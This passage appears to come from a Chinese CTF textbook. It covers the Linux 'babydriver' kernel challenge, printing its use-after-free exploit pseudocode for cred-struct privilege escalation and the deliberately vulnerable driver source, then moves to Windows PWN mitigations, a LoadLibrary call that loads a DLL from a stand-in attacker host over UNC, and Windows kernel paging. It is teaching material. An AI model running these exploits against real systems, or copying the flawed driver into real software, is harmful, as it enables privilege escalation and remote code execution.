每次在用户级别执行 `open("/dev/babydev")` 语句时，都会调用内核状态的 `babyopen` 函数。每次调用此函数都会为同一个 `babydev_struct` 变量赋值。但是，如果设备被打开两次，然后释放其中一个文件指针，但另一个文件指针中的 `babydev_struct.buf` 指针未被设置为零且指针仍然可用，则会触发 UAF 漏洞。

触发此漏洞的伪代码是。
```c
f1 = open("/dev/babydev", 2)
f2 = open("/dev/babydev", 2)
close(f1);
```

### 6.7.7 漏洞利用




在用户态二进制 PWN 中，最终目标是通过执行`system`或`execve`来启动 shell，但在内核 PWN 中，最终目标是提权。这需要对 Linux 内核的机制有一定了解。较早版本的 Linux 内核有一个`thread_info`结构体。

```c
struct thread_info {
    struct task_struct *task; /* main task structure */
    __u32 flags; /* low level flags */
    __u32 status; /* thread synchronous flags */
    __u32 cpu; /* current CPU */
    mm_segment_t addr_limit;
    unsigned int sig_on_uaccess_error:1;
    unsigned int uaccess_err:1; /* uaccess failed */
};
```

在这个结构体中，有一个指向另一个`task_struct`结构体的指针。

```c
struct task_struct {
    …
    /* objective and real subjective task credentials (COW) */
    const struct cred __rcu *real_cred;
    /* effective (overridable) subjective task credentials (COW) */
    const struct cred __rcu *cred;
    …
}
```

`cred`结构体用于存储与权限相关的信息。

```c
struct cred {
    atomic_t usage;
#ifdef CONFIG_DEBUG_CREDENTIALS
    atomic_t subscribers; /* number of processes subscribed */
    void *put_addr;
    unsigned magic;
#define CRED_MAGIC 0x43736564
#define CRED_MAGIC_DEAD 0x44656144
#endif
    kuid_t uid; // real UID of the task
    kgid_t gid; // real GID of the task
    kuid_t suid; // saved UID of the task
    kgid_t sgid; // saved GID of the task
    kuid_t euid; // effective UID of the task
    kgid_t egid; // effective GID of the task
    kuid_t fsuid; // UID for VFS ops
    kgid_t fsgid; // GID for VFS ops
    unsigned securebits; // SUID-less security management
    kernel_cap_t cap_inheritable; // caps our children can inherit
    kernel_cap_t cap_permitted; // caps we're permitted
    kernel_cap_t cap_effective; // caps we can actually use
    kernel_cap_t cap_bset; // capability bounding set
    kernel_cap_t cap_ambient; // Ambient capability set
#ifdef CONFIG_KEYS
    unsigned char jit_keyring; // default keyring to attach requested keys to
    struct key __rcu *session_keyring; // keyring inherited over fork
    struct key *process_keyring; // keyring private to this process
    struct key *thread_keyring; // keyring private to this thread
    struct key *request_key_auth; // assumed request_key authority
#endif
#ifdef CONFIG_SECURITY
    void *security; // subjective LSM security
#endif
    struct user_struct *user; // real user ID subscription
    struct user_namespace *user_ns; // user_ns the caps and keyrings are relative to
    struct group_info *group_info; // supplementary groups for euid/fsgid
    struct rcu_head rcu; // RCU deletion hook
};
```

获取`thread_info`地址的内核代码。

```c
#ifdef CONFIG_KASAN
#define KASAN_STACK_ORDER 1
#else
#define KASAN_STACK_ORDER 0
#endif
#define PAGE_SHIFT 12
#define PAGE_SIZE (_AC(1, UL) << PAGE_SHIFT)
// x86_64
#define THREAD_SIZE (PAGE_SIZE << THREAD_SIZE_ORDER)
static inline struct thread_info *current_thread_info(void) {
    return (struct thread_info *)(current_top_of_stack() - THREAD_SIZE);
}
```

因此，在较旧的内核版本中，进程进入内核态后，在当前栈顶地址偏移`0x4000`或`0x8000`（由内核编译时的配置决定）处，你可以获取`thread_info`地址，从而得到`task_struct`的地址，进而得到`cred`地址，其中保存了当前进程的权限信息。读者可以使用 GDB 调试来跟踪上述过程，追踪`cred`结构体的地址，查看其中的权限信息是否与当前进程匹配。然而，在新版本的内核中，结构体已经改变，一个全局链表存储了`task_struct`信息。内核首先获取当前进程`task_struct`的地址，然后将`thread_info`和`cred`的地址存储在该结构体中，但`cred`结构体存储在`task_struct`中这一事实并未改变。

`cred`结构体存储了当前进程的权限信息，因此在内核 PWN 中，最终目标是修改`cred`结构体。那么，如何利用这个挑战中的漏洞来修改当前进程的`cred`呢？有一个简单的方法，因为`cred`结构体的大小是`0xa8`，当创建一个新进程时，内核会请求一个`0xa8`大小的堆来存储`cred`结构体。因此思路如下：请求一个`0xa8`字节的堆块（`babyioctl`可以做到），将其赋值给`babydev_struct.buf`，释放它，然后创建一个新进程，这样释放的`0xa8`大小的堆块就会被分配给新进程的`cred`结构体；由于存在 UAF 漏洞，`cred`结构体的内容是可控的。只需将权限控制字段改为`0`（root 的 UID），这样新创建的进程就能获得 root 权限，达到提权的目的。伪代码如下。

```c
fd1 = open("/dev/babydev", 2);
fd2 = open("/dev/babydev", 2);
ioctl(fd1, 0x10001, 0xa8);
close(fd1);
pid = fork();
if pid == 0:
    write(fd2, 0*24, 24);
    system("/bin/sh");
```

上述利用方法仅适用于像本挑战中这样的较低版本内核，因为较新版本的内核已经对此进行了修补。在内核中，堆分配依赖于`kmem_cache`结构体。`kmalloc`通过其大小在`kmalloc_caches`中找到合适的`kmem_cache`结构体。相比之下，`cred`有一个专用的`kmem_cache`结构体全局变量`cred_jar`，它在内核启动时初始化。

```c
void __init cred_init(void) {
    // allocate a slab in which we can store credentials
    cred_jar = kmem_cache_create("cred_jar", sizeof(struct cred), 0,
        SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT, NULL);
}
```

在旧版本中，初始化`cred_jar`的标志与初始化`kmalloc_caches`的标志相同，这导致“`cred_jar == kmalloc_caches[2]`”，因此驱动程序调用`kmalloc`分配一个大小为`0xa8`的堆块然后释放它，这个堆块会被重新分配给`cred`结构体，因为它们的`kmem_cache`是相同的。在新版本中，`cred_jar`创建的标志与`kmalloc_caches[2]`创建的标志不同，本挑战中使用的方法在新版本内核中无法使用。想了解更多细节的读者可以自行研究 Linux 内核源代码，并比较新旧版本。

### 6.7.8 PWN Linux 总结

俗话说，万事开头难，只要一只脚踏入了 Linux 内核的大门，从头到尾理解整个内核挑战的攻击过程，接下来要做的就是积累知识，学习利用 Linux 内核的各种方法。内核有许多保护机制，根据环境的不同，利用方法也各不相同。CTF PWN 漏洞利用包括：基于之前遇到的类似挑战、基于经验，以及基于基础知识和个人“灵巧性”的创新利用。

第一种可以想象为题海战术，做大量以前 CTF 中出现过的内核 PWN 挑战。如果想不出利用内核的方法，可以参考别人的 writeup，然后总结挑战。第二种需要扎实的基本功和对 Linux 内核源代码的一定理解。你需要首先使用搜索引擎来解决挑战。如果无法解决挑战，那么阅读源代码。然后结合你的深入思考和经验，想出新的利用方法。这种方法更类似于实际的内核漏洞挖掘思路。

### 6.7.9 Linux Kernel PWN Babydriver 源代码



// babydriver.c

#include <linux/init.h>
#include <linux/module.h>
#include <linux/slab.h>
#include <linux/cdev.h>
#include <asm/uaccess.h>
#include <linux/types.h>
#include <linux/fs.h>

MODULE_LICENSE("Dual BSD/GPL");
MODULE_AUTHOR("xxxx");

struct babydevice_t {
    char *buf;
    long len;
};

struct babydevice_t babydev_struct;
static struct class *buttons_cls;
dev_t babydevn;
struct cdev babycdev;

ssize_t babyread(struct file *filp, char __user *buf, size_t count, loff_t *f_pos) {
    int result;
    if (!babydev_struct.buf)
        return -1;
    result = -2;
    if (babydev_struct.len > count) {
        raw_copy_to_user(buf, babydev_struct.buf, count);
        result = count;
    }
    return result;
}

ssize_t babywrite(struct file *filp, const char __user *buf, size_t count, loff_t *f_pos) {
    int result;
    if (!babydev_struct.buf)
        return -1;
    result = -2;
    if (babydev_struct.len > count) {
        raw_copy_from_user(babydev_struct.buf, buf, count);
        result = count;
    }
    return result;
}

static long babyioctl(struct file* filp , unsigned int cmd , unsigned long arg) {
    int result;
    if (cmd == 65537) {
        kfree(babydev_struct.buf);
        babydev_struct.buf = kmalloc(arg, GFP_KERNEL);
        babydev_struct.len = arg;
        printk("alloc done\n");
        result = 0;
    } else {
        printk(KERN_ERR "default:arg is %ld\n", arg);
        result = -22;
    }
    return result;
}

int babyopen(struct inode *inode, struct file *filp) {
    babydev_struct.buf = kmem_cache_alloc_trace(kmalloc_caches[6], 37748928, 64);
    babydev_struct.len = 64;
    printk("device open\n");
    return 0;
}

int babyrelease(struct inode *inode, struct file *filp) {
    kfree(babydev_struct.buf);
    printk("device release\n");
    return 0;
}

struct file_operations babyfops = {
    .owner = THIS_MODULE,
    .read = babyread,
    .write = babywrite,
    .unlocked_ioctl = babyioctl,
    .open = babyopen,
    .release = babyrelease,
};

int babydriver_init(void) {
    int result, err;
    struct device *i;
    result = alloc_chrdev_region(&babydevn, 0, 1, "babydev");
    if (result >= 0) {
        cdev_init(&babycdev, &babyfops);
        babycdev.owner = THIS_MODULE;
        err = cdev_add(&babycdev, babydevn, 1);
        if (err >= 0) {
            buttons_cls = class_create(THIS_MODULE, "babydev");
            if (buttons_cls) {
                i = device_create(buttons_cls, 0, babydevn, 0, "babydev");
                if (i)
                    return 0;
                printk(KERN_ERR "create device failed\n");
                class_destroy(buttons_cls);
            } else {
                printk(KERN_ERR "create class failed\n");
            }
            cdev_del(&babycdev);
        } else {
            printk(KERN_ERR "cdev init failed\n");
        }
        unregister_chrdev_region(babydevn, 1);
        return result;
    }
    printk(KERN_ERR "alloc_chrdev_region failed\n");
    return 0;
}

void babydriver_exit(void) {
    device_destroy(buttons_cls, babydevn);
    class_destroy(buttons_cls);
    cdev_del(&babycdev);
    unregister_chrdev_region(babydevn, 1);
}

module_init(babydriver_init);
module_exit(babydriver_exit);

## 6.8 Windows 平台的 PWN

与 Linux 相比，Windows 系统更为庞大和复杂，默认配置中包含更多组件。由于绝大多数组件是闭源的，权限管理复杂，且内核实现不同，Windows 环境下的 PWN 挑战在 CTF 比赛中很少出现。但随着 CTF 战队整体实力的提升，Windows 平台的 PWN 挑战正逐渐受到关注。本节将重点介绍 Linux 与 Windows 的差异，并讲解 Windows 平台的 PWN 技术。

### 6.8.1 Windows 的权限管理

Windows 默认的权限管理比 Linux 更为复杂。传统的 Linux 权限管理基于所有者、组和访问掩码。通常，用户只需使用`chown`、`chgrp`和`chmod`这三个命令，即可完成 Linux 下文件权限的所有更改。在 Windows 中，每个用户的身份标识称为 SID，而对对象（文件、设备、内存区域等）的权限管理则由安全描述符控制。安全描述符包含所有者的 SID、组、自主访问控制列表和系统访问控制列表。访问控制列表是用于控制对象访问权限的列表，包含多个访问控制条目。每个访问控制条目描述了一个用户对当前对象的权限。

在 Windows 中，用户可以使用`icacls`命令修改对象的访问控制列表。`icacls`使用微软的安全描述符定义语言来详细说明安全描述符中包含的信息。

通过`icacls`查看文件权限。

```
C:\Users\bitma>icacls test.txt
test.txt NT AUTHORITY\SYSTEM:(F)
         BUILTIN\Administrators:(F)
         DESKTOP-JQF8ABP\bitma:(F)
Successfully processed 1 file; failed when processing 0 files
```

如你所见，SYSTEM、Administrators 和 bitma 这三个 SID 对`test.txt`拥有完全访问权限。现在尝试移除 bitma 对`test.txt`的访问权限。

```
C:\Users\bitma>icacls test.txt /inheritance:d
Processed files: test.txt
1 file successfully processed; failed when processing 0 files

C:\Users\bitma>icacls test.txt /remove bitma
Processed files: test.txt
1 file successfully processed; failed when processing 0 files

C:\Users\bitma>icacls test.txt
test.txt NT AUTHORITY\SYSTEM:(F)
         BUILTIN\Administrators:(F)
1 file successfully processed; failed when processing 0 files
```

请注意，修改文件的访问控制列表时，如果修改的访问控制条目是继承的，则应禁用继承属性。访问控制列表继承是 Windows 中的一种特殊机制，如果一个文件启用了访问控制列表继承，其访问控制列表将继承其父对象（本例中为`text.txt`所在目录）的访问控制列表中的访问控制条目。

### 6.8.2 Windows 的调用约定

32 位 Windows 通常使用`__stdcall`调用约定，参数按从右到左的顺序依次压入栈中，调用完成后，由被调用函数清除这些参数，函数的返回值放置在`EAX`寄存器中。

64 位 Windows 通常使用微软的 x64 调用约定，前四个参数分别放置在`RCX`、`RDX`、`R8`和`R9`寄存器中，更多的参数存储在栈上，返回值放置在`RAX`寄存器中。在此调用约定下，`RAX`、`RCX`、`RDX`、`R8`、`R9`、`R10`、`R11`由调用者保存，而`RBX`、`RBP`、`RDI`、`RSI`、`RSP`、`R12`、`R13`、`R14`、`R15`由被调用者保存。

### 6.8.3 Windows 的漏洞缓解机制

要解决 PWN 挑战，CTF 参赛者需要熟悉漏洞缓解机制。本节简要介绍常见的 Windows 漏洞缓解机制。由于部分漏洞缓解机制与编译器相关，本节使用的编译器是 MSVC 19.16.27025.1。

1.  栈保护

Windows 也有栈保护机制来缓解栈溢出攻击。然而，与 Linux 不同，Windows 的栈保护实现方式不同。例如。

```c
#include <cstdio>
#include <cstdlib>

int main(int argc, char* argv[]) {
    char name[100];
    printf("Name?: ");
    scanf("%s", name);
    printf("Hello, %s\n", name);
    return 0;
}
```

编译器编译后生成的汇编代码如图 6.18 所示。

![汇编代码](img/506531_1_En_6_Fig18_HTML.png)

图 6.18

汇编代码

如你所见，`__security_cookie`就是 Windows 的栈保护值。请注意，程序在将栈保护值放入栈之前，还会将其与`RSP`寄存器进行异或操作，这在一定程度上增强了保护级别，因为攻击者需要同时知道当前的栈顶地址和栈保护值才能利用栈溢出漏洞。

2.  DEP

DEP 与 Linux 下的 NX 保护机制类似，它使数据区的内存保护属性变为可读写但不可执行。这两种机制都旨在防止攻击者利用数据区放置可任意执行的恶意代码。

3.  CFG



CFG（控制流防护）是 Windows 支持的一种相对较新的保护机制。受保护的间接调用结果如图 6.19 所示。每个间接调用前都会由`_ _guard_dispatch_icall_fptr`函数检查函数指针。如果函数指针被修改为非法地址，程序将异常终止。

![CFG 汇编代码](img/506531_1_En_6_Fig19_HTML.png)

图 6.19

## 6.8.3 SEHOP、SafeSEH

SEH 是 Windows 特有的异常处理机制。在 32 位 Windows 中，SEH 信息是一个单向链表，存储在栈上。由于该信息包含 SEH Handler 的地址，覆盖 SEH 成为攻击早期 Windows 及其程序的常见手段，因此微软在新版 Windows 中引入了两项缓解措施：SEHOP 和 SafeSEH。SEHOP 检测 SEH 单向链表的末端是否指向固定的 SHE Handler，否则将异常终止程序。SafeSEH 检测当前使用的 SEH Handler 是否指向当前模块的有效地址，否则将异常终止程序。

### 6.8.4 堆随机化

Windows 有多种堆保护机制，其中最令人印象深刻的是 LFH 随机化。例如：

```c
#include <cstdio>
#include <cstdlib>
#include <Windows.h>
#define HALLOC(x) (HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (x)))
int main() {
    for(int i = 0; i < 20; i++) {
        printf("Alloc: %p\n", HALLOC(0x30));
    }
    return 0;
}
```

程序运行结果如下：

```
F:\Test\random>heap.exe
Alloc: 000002C58431EB10
Alloc: 000002C58431F0A0
Alloc: 000002C58431F0E0
Alloc: 000002C58431F120
Alloc: 000002C58431EE20
Alloc: 000002C58431F2E0
Alloc: 000002C58431F1E0
Alloc: 000002C58431EF20
Alloc: 000002C58431EF60
Alloc: 000002C58431EBA0
Alloc: 000002C58431F160
Alloc: 000002C58431F1A0
Alloc: 000002C58431EC20
Alloc: 000002C58431EFA0
Alloc: 000002C58431F220
Alloc: 000002C58431F260
Alloc: 000002C58431F2A0
Alloc: 000002C58431ECA0
Alloc: 000002C58431ED20
Alloc: 000002C58431F060
```

正常的内存分配器会为连续请求返回连续的地址，但如你所见，分配的地址并不连续，且没有规律。开启 LFH 后，堆块的分配是随机的，这使得攻击者更难利用。

### 6.8.5 Windows PWN 技术

#### 1. 从堆中泄露栈地址

通常情况下，堆中不存在栈地址，因为栈的内容通常比堆的内容存储时间短。然而，在 Windows 下存在一种特殊情况，导致堆内容中出现栈地址。安全研究员 j00ru 发现，在 CRT 初始化期间，由于使用了未初始化内存，一些包含栈地址的内容被复制到堆中。这样就有可能从堆中泄露栈地址并修改栈数据。此技术可用于 x86 和 x64 程序。

#### 2. LoadLibrary UNC 模块

由于在一般的 Windows PWN 挑战中无法直接执行系统函数，你需要使用各种 shellcode 来实现所需功能，但这相当繁琐，并且在测试 shellcode 时可能会遇到不同的本地和远程环境。如果你能调用`LoadLibrary`，工作量可以大大减少。

`LoadLibrary`是一个用于加载 DLL 的 Windows 函数。由于它支持 UNC 路径，你可以调用`LoadLibrary("\\attacker_ip\\malicious.dll")`来加载远程服务器上攻击者提供的 DLL，从而实现任意代码执行能力。这种攻击比 shellcode 执行更稳定。

值得一提的是，新版 Windows 10 引入了禁用远程镜像加载机制，如果在程序运行时启用了此缓解措施，则无法使用 UNC 路径加载远程 DLL。

## 6.9 Windows 内核 PWN

对于普通程序员来说，操作系统内核一直是一个神秘的地方，因为大多数程序员只负责使用操作系统内核提供的各种功能和接口，而常常不了解操作系统内核实现的细节，尤其是对于非开源的 Windows 操作系统。

如果系统内核离程序员如此遥远，我们为什么要花费时间和精力去研究它？因为系统内核运行在 CPU 的高特权级别，即使是 Windows 操作系统理论上的最高权限——System 权限，也无法与之匹配。如果我们拥有在内核级别操作的权限，我们就可以在系统中做任何我们想做的事情。尽管操作系统内核漏洞比应用程序级漏洞更难发现、更难利用，但它们仍然吸引着安全研究人员。

本节将带领读者进入 Windows 内核，探索其漏洞和利用技术，从 Windows 内核和系统架构的基础知识开始，然后逐步了解内核利用技术和内核缓解措施；同时，读者可以体验微软安全技术人员与黑客之间的技术较量，这将使读者对攻防有更深入的理解。

### 6.9.1 关于 Windows 操作系统

我们今天使用的 Windows 操作系统的底层架构继承自 Windows NT 4.0 版本。Windows 98/95 并不是真正的现代操作系统，而更像是 MS-DOS 的衍生品。为什么 Windows NT 4.0 是现代 Windows 操作系统的原型，什么才是真正的现代操作系统？让我们从 Intel 指令集架构开始，然后介绍 Windows 操作系统的组织结构。

#### 6.9.1.1 80386 与保护模式

纵观 Intel 处理器的历史，Intel 80386 是第一款 32 位处理器，而在此之前最先进的处理器也只有 16 位。x86 或 i386 架构现在通常指 Intel 80386 引入的指令集。从操作系统角度看，Intel 80386 带来的革命性变化提供了不同的执行模型，正是特权模型的出现使得现代操作系统的实现成为可能。

##### 1. 实模式

实模式是模拟 Intel 8086 处理器执行的方式，这是 Intel 8086 使用的模式。后来的 Intel 80386 处理器使用实模式来模拟旧处理器的执行，所有更新的 Intel 处理器在启动时都运行在实模式下，然后切换到其他执行模式。在实模式下只能访问 16 位寄存器，如`AX`、`BX`、`SP`、`BP`等，整个系统没有内存保护机制或真正的进程概念，最多只能使用 16 位段寄存器和 16 位偏移值访问 1MB 内存。MS-DOS 是典型的实模式操作系统，DOS 操作系统并没有真正的多处理概念，一次只能运行一个进程。正如读者稍后将看到的，现代 Windows 操作系统依赖于 Intel 处理器的保护模式来实现多处理。此外，DOS 没有内存隔离保护和特权层次的概念。换句话说，内核代码和用户代码之间没有区别，在 DOS 上运行的代码可以不受限制地修改任何内存。这是处理器执行模式的限制，不是微软不想做，而是处理器做不到。

##### 2. 保护模式



保护模式是英特尔 80386 引入的一种新执行模式，是现代操作系统实现的基石。首先，在保护模式下，英特尔设计了权限环（Ring）的概念，其思想是实现四个环，从`Ring0`到`Ring3`。`Ring0`拥有最高权限，系统内核可以在此执行许多特权指令。`Ring3`权限最低，供用户应用程序使用。`Ring1`和`Ring2`则用于中间特权级的代码，例如驱动程序。尽管在实践中，无论是 Windows 还是类 UNIX 系统的开发者都没有完全遵循英特尔的设计，他们最终只使用了`Ring0`和`Ring3`，其中`Ring0`用于执行操作系统内核、第三方驱动程序等，而`Ring3`用于执行用户代码。但权限隔离的思想无疑得到了应用。一些敏感的寄存器操作指令，例如用于全局描述符表寄存器操作的`lgdt`、用于中断描述符表操作的`lidt`、用于模型特定寄存器（MSR）操作的`wrmsr`，以及直接 IO 操作指令`in`和`out`，都变成了只能在`Ring0`下执行的特权指令。此外，英特尔将内存与权限环挂钩，使得`Ring0`指令可以访问`Ring0`和`Ring3`内存，而`Ring3`指令只能访问`Ring3`内存，访问`Ring0`内存会触发通用保护异常。在我们进一步理解这种保护机制如何实现之前，我们需要了解现代操作系统如何通过保护模式处理器来寻址内存。

### 6.9.1.2 Windows 操作系统寻址

现代操作系统的内存寻址是通过内存分段和内存分页实现的，其中分段机制是实模式的遗留，而分页机制是新引入的。因此，实际的分段机制并未发挥任何作用，Windows 内核通过一种称为平坦寻址的方式“架空”了分段机制。平坦寻址意味着段表（全局描述符表）中的项（段选择子）都指向内存的同一区域，因此无论我们访问`CS`、`DS`还是`SS`段寄存器都没有区别（存在一些例外，例如`FS`或`GS`在用户态下始终指向线程环境块`TEB`，在内核态下指向处理器控制区域`KPCR`）。当然，要理解这个过程，需要清楚段寻址的过程。

首先，操作系统内核通过段表存储分段信息。由于在保护模式下运行的现代操作系统是一个多进程并行系统，每个进程都有自己的段表，即全局描述符表（`GDT`）。英特尔设计了`GDTR`寄存器来存储进程的`GDT`基地址，当进程上下文切换时，`GDTR`也会相应改变，始终对应当前进程的`GDT`基地址，而`GDT`操作指令是特权指令，只能在`Ring0`下执行。

图 6.20 是英特尔官方文档中`GDT`结构的图形化描述，注意其中不仅包含`GDT`，还包含`LDT`，这不是我们关注的重点。目标内存地址的虚拟地址被分为两部分，一部分存储在称为段选择子的段寄存器中，另一部分是我们要访问的地址，即偏移量，参见图 6.21。

![](img/506531_1_En_6_Fig20_HTML.png)

图 6.20

`GDT`结构。（来自英特尔文档）。

![](img/506531_1_En_6_Fig21_HTML.png)

图 6.21

偏移代码

我们尝试用 Windbg 观察这个过程。首先，我们使用 Windbg 设置一个双机调试会话（我们稍后会解释如何设置双机调试），然后执行`.process`命令查看当前进程上下文，这将返回当前进程的`EPROCESS`地址，你可以使用`!process`命令确定`EPROCESS`地址以查看进程信息。在图 6.22 中，该进程位于系统进程上下文中`NT`模块的一个断点处。然后使用`r`命令查看`GDTR`和`CS`寄存器的内容。

![](img/506531_1_En_6_Fig22_HTML.png)

图 6.22

Windbg 窗口

如图 6.23 所示，全局描述符项号`0x10`是一个基地址为`0`、上限为`0`的段。上限为`0`意味着没有上限，因此我们得到虚拟地址`0xfffff80149247cd0`和线性地址`0xfffff80149247cd0`。换句话说，虚拟地址与分段后的线性地址相同，这证实了上文描述的平坦寻址模式。尽管分段机制和全局描述符表在 Windows 上用处不大，但它们仍然实现了英特尔基于权限的环隔离思想。

![](img/506531_1_En_6_Fig23_HTML.png)

图 6.23

全局描述符项号`0x10`

图 6.24 显示了全局描述符表项的结构，其中第 13 位和第 14 位称为`DPL`，用于标识段的访问权限。

![](img/506531_1_En_6_Fig24_HTML.png)

图 6.24

全局描述符表的结构

如果在内存访问期间违反了这样的规则，它将触发中断描述符表`IDT`中的异常#0，即通用保护异常，这是一种内存访问违规。

获得线性地址后，下一个问题是如何获得线性地址对应的物理地址，即内存的真实位置。毫无疑问，这是通过分页机制实现的。

分页机制通常通过两级结构实现：页目录和页表，其中的项分别称为页目录项（`PDE`）和页表项（`PTE`）。类似于 Windows 的处理表结构，分页机制通过使用两级稀疏表来节省内存空间。页目录项保存页表的基地址，而页表项保存实际物理内存页的物理基地址。我们之前转换的线性地址也用作“选择子”。那么问题是如何获得页目录的基地址？事实上，类似于全局描述符表，页目录基地址也存储在一个寄存器中，但它存储在`CR3`寄存器中，而不是专用寄存器，因此`CR3`也称为页目录基址寄存器`PDBR`，参见图 6.25。

![](img/506531_1_En_6_Fig25_HTML.png)

图 6.25

`CR3`寄存器的结构（图片来自英特尔文档）

英特尔处理器支持三种分页架构：32 位分页、`PAE`和 4 级分页。32 位分页是 32 位处理器时代使用的分页模型，支持最大 4GB 的物理内存，这是该分页的一个限制。`PAE`也是 32 位处理器使用的分页结构，它旨在通过将页目录`PD`和页表`PT`的两级结构更改为页目录指针`PDP`、页目录`PD`和页表`PT`的三级结构，使操作系统能够支持更多物理内存，从而实现将 32 位线性地址映射到 52 位物理地址的目标，扩展了 32 位处理器的寻址能力。4 级分页，顾名思义，在`PAE`的基础上增加了`PML4`，将 48 位线性地址映射到 52 位物理地址。



以下内容基于支持 4 级寻址的 64 位 Windows 10 系统，寻址过程参见图 6.26。首先，我们从`CR3`寄存器获取 PML4 表的基地址，并通过`r cr3`命令读取`CR3`寄存器的值。

![](img/506531_1_En_6_Fig26_HTML.png)

图 6.26

寻址过程。（图片来自 Intel 文档）

`CR3`寄存器的值为`0x1aa002`（参见图 6.27），其中还包含标志位和保留字段，其结构如图 6.28 所示。

![](img/506531_1_En_6_Fig27_HTML.png)

图 6.27

显示`CR3`寄存器的值

![](img/506531_1_En_6_Fig28_HTML.png)

图 6.28

`CR3`寄存器的结构。（图片来自 Intel 文档）

根据规则，我们取`CR3`的高 12 位，因此 PML4 的基地址为`0x1aa000`，线性地址的第 39 至 47 位表示 PML4E 的序号，即条目`0x1f0`，参见图 6.29。由于`CR3`寄存器指定的 PML4 内存地址是物理内存地址，我们需要在 Windbg 中使用扩展命令`!dq`进行观察。

![](img/506531_1_En_6_Fig29_HTML.png)

图 6.29

PML4E 数据

PML4E（即`0x1f0`条目）的值为`0x4a08063`（参见图 6.30），它也有其结构类型，参见图 6.31，其中低 12 位以下的值作为标志位存在，根据此规则，PDPT 的基地址为`0x4a08000`（物理地址）。同时，线性地址的第 30 至 38 位表示 PDPTE 的序号，该序号为 5（参见图 6.32），从而得到 PDPTE 为`0x4a09063`，参见图 6.33。

![](img/506531_1_En_6_Fig30_HTML.png)

图 6.30

使用`!dq`显示 PML4E

![](img/506531_1_En_6_Fig31_HTML.png)

图 6.31

PML4E 的结构（图片来自 Intel 文档）

![](img/506531_1_En_6_Fig32_HTML.png)

图 6.32

获取 PDPTE 的序号

![](img/506531_1_En_6_Fig33_HTML.png)

图 6.33

获取 PDPTE 的值

PDPTE 的结构如图 6.34 所示，其中 PD 的基地址为`0x4a09000`。线性地址的第 21 至 29 位表示 PDE 的序号，计算得出为`0x49`。

![](img/506531_1_En_6_Fig34_HTML.png)

图 6.34

PDPTE 的结构（图片来自 Intel 文档）

类似地，通过`!dq`命令访问物理内存，得到 PDE `0x49`的值为`0x4a17063`，参见图 6.35。

![](img/506531_1_En_6_Fig35_HTML.png)

图 6.35

获取 PDE 的值

PDE 的结构如图 6.36 所示，其低 12 位同样用于标志位和保留位。因此，计算得出 PT 的基地址为`0x4a17000`（物理地址）。线性地址的第 12 至 20 位是 PTE 的序号，计算得出序号为`0x47`。通过`!dq`读取物理内存以查看 PTE `0x47`的内容，我们可以得到值`0x90000000323d021`，参见图 6.37。

![](img/506531_1_En_6_Fig36_HTML.png)

图 6.36

PDE 的结构。（图片来自 Intel 文档）

![](img/506531_1_En_6_Fig37_HTML.png)

图 6.37

获取 PTE 的值

根据 PTE 的结构（图 6.38），物理页帧的地址为`0x323d000`。线性地址的第 0 至 11 位（即低 12 位）表示 4 KB 物理内存页内的偏移值，即`0xcd0`。因此，线性地址`0xFFFFF80149247CD0`对应的物理内存地址为`0x323dcd0`，参见图 6.39。

![](img/506531_1_En_6_Fig38_HTML.png)

图 6.38

PTE 的结构。（图片来自 Intel 文档）

![](img/506531_1_En_6_Fig39_HTML.png)

图 6.39

获取 PTE

为了验证，我们分别使用`dq`命令访问虚拟内存和`!dq`命令访问物理内存，并比较内存数据结果，参见图 6.40。我们可以发现数据完全相同，这表明虚拟地址`0xFFFFF80149247CD0`指向物理地址`0x323dcd0`。在理解了内存分页过程后，让我们看看权限环的概念如何在内存分页中体现。U/S 位用于描述表项所代表的内存空间的访问权限，如果 U/S 为 0，则权限环 3 的代码无法访问此内存空间。因此，Windows 通过此机制将内存分为两部分：用户空间和内核空间。

![](img/506531_1_En_6_Fig40_HTML.png)

图 6.40

使用`dq`和`!dq`获取 PTE 值

### 6.9.1.3 Windows 操作系统架构

通过内存分段和分页机制，Windows 系统将内存划分为用户空间和系统空间。每个进程都有自己独立的虚拟内存空间，每个进程的虚拟内存空间是独立且相等的，并且进程的虚拟内存空间总和可以远大于物理内存空间。只有在访问进程的虚拟内存时，相应的虚拟地址空间才会映射到实际的物理内存，这是通过缺页中断完成的。进程内的虚拟内存空间也分为两部分：用户空间和内核空间。每个进程的用户空间映射到物理内存的独立区域，但内核空间由所有进程共享；换句话说，每个进程的内核空间映射到相同的物理内存区域。

当然，也有一些例外，例如只有内核空间的系统进程，它们是所有内核线程的容器。图 6.41 展示了 Windows 操作系统的整体架构，运行在用户空间的部分包含用户进程、子系统、系统服务和系统进程。当然，这些划分有重叠，但最终用户状态代码依赖`ntdll.dll`来访问内核状态。`ntdll.dll`为用户状态程序提供了一组系统调用，以使用系统内核的功能。这些调用被称为原生 API，其实现方式类似于类 UNIX 操作系统，通过中断或快速系统调用（`sysenter`）切换到内核状态，随后通过系统服务分发表（`SSDT`）分发调用。

![](img/506531_1_En_6_Fig41_HTML.png)

图 6.41

Windows 操作系统的整体架构。（图片来自 MSDN 文档）

Windows 内核由两部分组成：内核执行体和内核核心，这是微软的定义。内核执行体指的是 Windows 内核的上层，包括 I/O 管理器、进程管理器、内存管理器等，但实际上，这些“管理器”只是 NT 模块中的一系列函数。内核核心由 NT 模块的一些底层支持函数组成。与类 UNIX 内核不同，Windows 操作系统的图形部分也在内核空间中实现，Windows 提供 Shadow SSDT 来分发图形调用，这些调用独立于 NT 模块，存储在`win32k.sys`和`dxgkrnl.sys`等模块中。



内核空间的另一个重要组成部分是驱动程序。对于 Windows 操作系统，内核驱动程序可以完全不依赖任何硬件运行，这仅仅意味着代码在内核状态下执行。内核驱动程序包括第三方驱动程序和系统自带的驱动程序，Windows 内核可执行文件中的 I/O 管理器负责与内核驱动程序交互。内核驱动程序的交互设计类似于 Windows 用户态 GUI 的消息传递机制，它提供了一个称为`IRP`的消息包。内核驱动程序通过设备对象栈顺序处理`IRP`消息包，并与内核可执行文件的 I/O 管理器交互以获取反馈。当用户态应用程序想要访问内核驱动程序并传递数据时，它需要调用一个用户态相关的 Native API，该 API 将调用内核可执行文件 I/O 管理器中相应的函数。这些函数负责处理用户态请求并生成要传递给内核驱动程序的`IRP`包。

Windows 内核的底层是 HAL 硬件抽象层，其中包含针对许多不同硬件平台实现相同功能的代码，目的是将硬件差异与上层隔离，使上层能够使用统一的接口。

#### 6.9.1.4 Windows 内核调试环境

